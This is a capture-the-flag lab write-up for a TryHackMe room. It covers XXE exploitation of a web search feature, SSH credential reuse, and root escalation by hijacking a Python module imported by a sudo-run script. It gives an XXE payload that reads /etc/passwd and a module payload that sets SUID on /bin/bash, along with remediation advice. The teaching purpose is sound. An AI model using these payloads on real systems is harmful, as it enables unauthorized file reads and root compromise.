# Bounty Hunter — TryHackMe

**Category:** Web Exploitation (XXE) / Linux Privilege Escalation
**Difficulty:** Easy

## Overview

A "bug bounty" themed web app that accepts XML input for a search feature —
classic setup for an **XML External Entity (XXE)** injection. The path is
web recon → source review → XXE file read → credential reuse over SSH →
Python `sudo` script with an importable, writable library → privesc.

## Recon

```
$ nmap -sC -sV -oN nmap.txt <target>
```

- `22/tcp` SSH, `80/tcp` HTTP
- The app's "search" feature submits XML directly to the server; viewing
  page source shows the raw XML payload structure being sent, which is the
  tell that user input reaches an XML parser server-side

## Exploitation

Classic XXE payload substituting an external entity that reads a local file
instead of the expected search term:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<bugreport>
  <title>&xxe;</title>
  ...
</bugreport>
```

The app reflects `/etc/passwd` contents back in the response — confirming
the parser resolves external entities (i.e., it wasn't hardened against
XXE by disabling `DOCTYPE`/external entity resolution). From there, the
same technique reads application source and a user's SSH key material,
providing credentials for a low-privilege shell over SSH.

## Privilege Escalation

```
sudo -l
```

shows the low-priv user can run a specific Python script as root. The
script `import`s a local module by name without a fully-qualified/locked
path — and that module lives somewhere the current user can write to.
Overwriting the imported module with a malicious payload (e.g., a call to
spawn a root shell) and then running the sudo'd script executes attacker
code as root the moment Python's import resolves it:

```python
# malicious version of the imported module
import os
os.system("chmod +s /bin/bash")
```

```
sudo /usr/bin/python3.8 /path/to/authorized_script.py
/bin/bash -p
```

This is a **Python library/module hijacking** privesc: the sudo rule itself
is narrowly scoped and looks reasonable on paper, but the script's import
resolution trusts a writable path.

## Remediation

- Disable DTD processing / external entity resolution in the XML parser
  (e.g., in Python's `lxml`, set `resolve_entities=False`; in Java, disable
  `DOCTYPE` declarations entirely) — this is the actual fix, not just input
  validation
- Never accept raw, unrestricted XML from untrusted input where the parser
  configuration isn't explicitly hardened
- For the sudo script: pin imports to absolute, root-owned, non-writable
  paths, or better, avoid granting `sudo` on scripts that dynamically import
  modules at all
- File permissions: any file/module a root-run script touches should not be
  writable by the account permitted to trigger that script

## MITRE ATT&CK Mapping

| Tactic | Technique | ID |
|---|---|---|
| Initial Access | Exploit Public-Facing Application | T1190 |
| Credential Access | Unsecured Credentials (SSH keys) | T1552.004 |
| Privilege Escalation | Hijack Execution Flow (module/library) | T1574 |
| Privilege Escalation | Abuse Elevation Control Mechanism (sudo) | T1548.003 |

## Flags

`[REDACTED]` — per TryHackMe's writeup guidelines.
